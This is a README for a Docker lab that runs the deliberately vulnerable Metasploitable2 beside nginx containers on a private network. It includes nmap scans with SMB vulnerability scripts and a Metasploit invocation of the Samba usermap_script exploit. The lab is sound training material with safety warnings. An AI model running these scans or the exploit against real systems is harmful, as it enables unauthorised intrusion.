# Docker Cybersecurity Lab

A small Docker lab for learning network discovery and security testing with intentionally vulnerable services.

> **Safety:** use this lab only on a machine you control. Do not publish container ports or attach these containers to trusted or production networks. Metasploitable is deliberately vulnerable. The setup below avoids Docker's `--privileged` mode.

## Requirements

- Docker Engine
- `nmap` on the host
- Metasploit only for the optional Samba exercise

## Create the lab network

```sh
docker network create --driver bridge lab-cyber
```

## Start the containers

```sh
docker run -d --name metasploitable2 \
  --network lab-cyber \
  -it tleemcjr/metasploitable2 \
  /bin/bash -c "/etc/init.d/rc 2 && /bin/bash"

docker run -d --name srv-web-corp --network lab-cyber ubuntu/nginx:latest
docker run -d --name srv-main --network lab-cyber ubuntu/nginx:latest
```

The services are connected through a private bridge network and no host ports are published.

## Check the lab

```sh
docker ps
docker network inspect lab-cyber
```

The screenshots in [`imgs/`](./imgs/) show example output from the original setup.

## Find the Metasploitable address

```sh
TARGET_IP=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' metasploitable2)
printf 'Metasploitable IP: %s\n' "$TARGET_IP"
```

## Network discovery

```sh
sudo nmap -Pn -sS -p- "$TARGET_IP"
sudo nmap -sV -vv --script='smb-vuln-ms*' -p445 "$TARGET_IP" -oX result.xml
```

These commands are intended for the lab container only. Keep the target off public and production networks.

## Optional Samba exercise

Run this only against the Metasploitable container created above:

```text
msfconsole -q
use exploit/multi/samba/usermap_script
set RHOSTS <TARGET_IP>
exploit
```

## Access a container

```sh
docker exec -it -u 0 srv-main /bin/bash
```

## Remove the lab

```sh
docker rm -f metasploitable2 srv-web-corp srv-main
docker network rm lab-cyber
```
